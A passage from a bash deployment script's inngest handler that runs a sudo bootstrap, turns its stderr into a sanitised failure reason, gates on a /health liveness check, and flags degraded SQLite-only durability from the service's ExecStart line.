    # bootstrap invoked over sudo could inherit the project selector. #6555 superseded that: the
    # inngest units now read DOPPLER_PROJECT from EnvironmentFile=/etc/default/inngest-server
    # (written at cloud-init:324 / the bootstrap heredoc + in-place augment), so the sudo-inherited
    # env is no longer the delivery path. Removed here + from both sudoers env_keep copies. On this
    # (web) host the bootstrap's `soleur` default at :47 remains correct regardless.
    if ! sudo --preserve-env=INNGEST_CLI_VERSION,INNGEST_CLI_SHA256,VECTOR_CLI_VERSION,VECTOR_CLI_SHA256 \
        /usr/bin/bash /tmp/inngest-extract/inngest-bootstrap.sh 2> "$BOOTSTRAP_STDERR"; then
      # Extract a SHORT (≤400 char) reason suffix from the stderr tail so
      # cat-deploy-state's JSON reason field carries actionable detail.
      # Strip control bytes that would break JSON encoding.
      stderr_tail=$(tail -c 600 "$BOOTSTRAP_STDERR" 2>/dev/null \
        | tr -d '\r' | tr '\n' '|' | tr -dc '[:print:]|' | tail -c 400)
      logger -t "$LOG_TAG" "FAILED: inngest-bootstrap.sh non-zero exit; stderr_tail=${stderr_tail}"
      rm -rf "$INNGEST_EXTRACT_DIR"
      # Reason field carries the stderr tail so cat-deploy-state surfaces it
      # via /hooks/deploy-status without requiring SSH to journalctl.
      final_write_state 1 "inngest_bootstrap_failed:${stderr_tail}"
      exit 1
    fi

    rm -rf "$INNGEST_EXTRACT_DIR"

    # Post-bootstrap health gate (#4652, reframed #5159). The bootstrap restarts
    # inngest-server with the new ExecStart (--poll-interval / --sdk-url). The
    # HARD gate is /health (process liveness) — verify_inngest_health returns 1
    # only when /health is unreachable. The cron-plan probe inside it is ADVISORY:
    # deploying the INNGEST image cannot re-arm web-platform crons (only a
    # web-platform redeploy re-registers and re-arms; a standalone inngest restart
    # de-plans crons until that, or the server's cron health check for a stored
    # function (#12787); the loopback PUT is a modified:false no-op, proven #5159).
    # So a de-planned registry here is NOT a deploy failure; persistent de-plans are caught out-of-band by the Sentry cron
    # monitors (apps/web-platform/infra/sentry/cron-monitors.tf, failure_issue
    # _threshold=1). See the H9 runbook for recovery.
    set +e
    verify_inngest_health
    VERIFY_RC=$?
    set -e
    if [[ "$VERIFY_RC" -ne 0 ]]; then
      logger -t "$LOG_TAG" "FAILED: inngest deploy /health liveness check (cron-plan is advisory post-#5159)"
      final_write_state 1 "inngest_health_failed"
      exit 1
    fi

    # #5547 Gap 3: distinguish a degraded-durability deploy (SQLite-only
    # fail-safe — Redis not ready) from a healthy durable one so
    # /hooks/deploy-status .reason surfaces it without SSH. The bootstrap exits 0
    # in both cases (the server stays available). The AUTHORITATIVE signal is the
    # WRITTEN ExecStart lacking the --postgres-max-open-conns durable sentinel
    # (re-derived below; #5560 — the postgres/redis URIs are env-delivered now, so
    # the non-secret --postgres-max-open-conns flag is the durable marker on argv).
    # The bootstrap-stderr INNGEST_DURABLE_DEGRADED marker is only a SECONDARY
    # cross-check OR'd in here: the legacy stderr-tail→reason path (line ~957)
    # fires only on a NON-zero bootstrap exit, so on this 0-exit success path the
    # marker is not the load-bearing carrier — the ExecStart re-derivation is.
    inngest_exec_start=$(systemctl show -p ExecStart inngest-server.service 2>/dev/null || true)
    if [[ "$inngest_exec_start" != *'--postgres-max-open-conns'* ]] \
       || grep -q 'INNGEST_DURABLE_DEGRADED' "$BOOTSTRAP_STDERR" 2>/dev/null; then
      logger -t "$LOG_TAG" "SUCCESS: inngest $IMAGE:$TAG deployed (degraded durability — SQLite-only; durable Redis not ready, #5547)"
      final_write_state 0 "success_degraded_durability"
    else
      logger -t "$LOG_TAG" "SUCCESS: inngest $IMAGE:$TAG deployed"
      final_write_state 0 "success"
    fi
    ;;
  *)
    logger -t "$LOG_TAG" "ERROR: no deploy handler for '$COMPONENT'"
    echo "Error: no deploy handler for '$COMPONENT'" >&2
    final_write_state 1 "no_handler"
    exit 1
    ;;
esac
